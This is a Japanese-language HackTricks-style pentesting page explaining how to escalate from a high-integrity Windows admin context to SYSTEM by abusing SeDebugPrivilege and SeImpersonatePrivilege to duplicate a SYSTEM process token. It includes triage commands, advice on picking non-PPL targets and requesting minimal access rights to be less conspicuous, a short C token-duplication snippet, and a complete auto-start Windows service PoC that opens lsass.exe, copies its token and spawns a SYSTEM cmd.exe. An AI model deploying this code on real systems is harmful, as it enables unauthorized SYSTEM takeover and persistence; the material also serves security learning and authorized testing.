# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - トークンのコピー

{{#include ../../banners/hacktricks-training.md}}

このページでは、すでに**手動でトークンを窃取する**ための権限を持つ**高整合性**コンテキストから、**`SeDebugPrivilege`** と **`SeImpersonatePrivilege`** を使って適切な**SYSTEM**プロセスを開き、そのトークンを**複製**し、そのトークンを使って**新しいプロセスを起動する**方法を説明します。

特権を持つ管理者プロセスから手早く`SYSTEM`シェルを取得したいだけなら、こちらも確認してください：

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

プロセスハンドルを取得する手段が**なく**、**`SeImpersonatePrivilege`** は持っている場合は、通常**名前付きパイプ／Potato**の手法のほうが簡単です：

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>迅速なトリアージ

トークンをコピーする方法を試す前に、現在のプロセスがすでに有用なコンテキストにあることを確認してください：

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** があれば、通常ならDACLによってアクセスを拒否される場合でも、多くの**保護されていない** SYSTEMプロセスを開けます。
- その後、**`CreateProcessWithTokenW`** を実際に使えるようにするのが **`SeImpersonatePrivilege`** です。
- トークンをコピーする方法で取得できるのが弱い、またはフィルター処理されたSYSTEMトークンだけなら、**別のSYSTEMプロセス**から窃取してください。

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>対象プロセスは慎重に選ぶ

この手法は通常 **`lsass.exe`** を対象に説明されますが、最近のWindowsでは多くの場合、**対象として不適切**です：

- **LSA Protection / RunAsPPL**が有効な場合、**`lsass.exe`** は保護されているため、`SeDebugPrivilege`を持つ通常の管理者プロセスでも開けません。<sup>[[2]](#references)</sup>
- **PPLではないSYSTEMプロセス**、たとえば **`winlogon.exe`**、**`wininit.exe`**、**`services.exe`**、または起動初期の **`svchost.exe`** インスタンスを優先してください。
- **保護プロセス**や、**`System`**、**`csrss.exe`** などの一部の特殊なプロセスは、この手法でユーザーモードから対象にするのは現実的ではありません。
- 昇格して実行した**Process Hacker / Process Explorer**を使い、複製する前に対象のトークンが必要な特権を実際に持っているか確認してください。

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>実際の使用で重要なAPIの詳細

公開されているPoCの多くは **`PROCESS_ALL_ACCESS`** と **`TOKEN_ALL_ACCESS`** を要求しますが、必要以上に目立ちます。実際には：

- 必要な権限だけを指定して対象プロセスを開きます（通常は **`PROCESS_QUERY_INFORMATION`** または **`PROCESS_QUERY_LIMITED_INFORMATION`**）。
- プロセス作成に必要な権限を指定してトークンを開きます：**`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**。
- **`DuplicateTokenEx(..., TokenPrimary, ...)`** を使って**プライマリトークン**を作成します。偽装トークンだけでは新しいプロセスを作成できません。
- **`CreateProcessWithTokenW`** が **`1314`** で失敗した場合は、**`CreateProcessAsUserW`** に切り替えてください。
- **サービス／セッション0**から起動する場合、**`CreateProcessWithTokenW`** では子プロセスは**呼び出し元のセッション**にとどまることに注意してください。表示可能なデスクトップシェルが必要な場合は、**`CreateProcessAsUserW`** を使用し、トークンを目的のセッションに移動します。<sup>[[1]](#references)</sup>

最小限の最新のフローは次のとおりです。

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>サービス全体のPoC

次のコードは、**特権`SeDebugPrivilege`および`SeImpersonatePrivilege`を悪用**して、**SYSTEMとして実行されているプロセス**から、**すべてのトークン特権**を持つトークンをコピーします。この場合、このコードを**Windowsサービスのバイナリ**としてコンパイルして使用し、このプリミティブが機能することを確認できます。<sup>[[3]](#references)</sup>

**昇格が行われるコードの主要部分**は、**`Exploit`** 関数内にあります。この関数内では、**`lsass.exe`** を検索し、その**トークンをコピー**してから、最後にそのトークンを使って、コピーしたトークンのすべての特権を持つ新しい **`cmd.exe`** を起動することがわかります。

最新のホストでは、多くの場合、**`lsass.exe`** を別の**非PPLのSYSTEMプロセス**（たとえば **`winlogon.exe`**、**`wininit.exe`**、または **`services.exe`**）に置き換える必要があります。

SYSTEMとして実行され、トークン特権のすべてまたは大部分を持つ他のプロセスには、**`services.exe`**、**`svchost.exe`**（最初のいくつかのもの）、**`wininit.exe`**、**`csrss.exe`** などがあります。一般に、**保護されたプロセスからトークンをコピーすることはできない**ので注意してください。

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [CreateProcessWithTokenW 関数（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [追加されたLSA保護を構成する（Microsoft Learn）](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [プログラムをサービスとして実行する（cboard.cprogramming.com）– PoCで使用されているWindowsサービスの骨組み](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
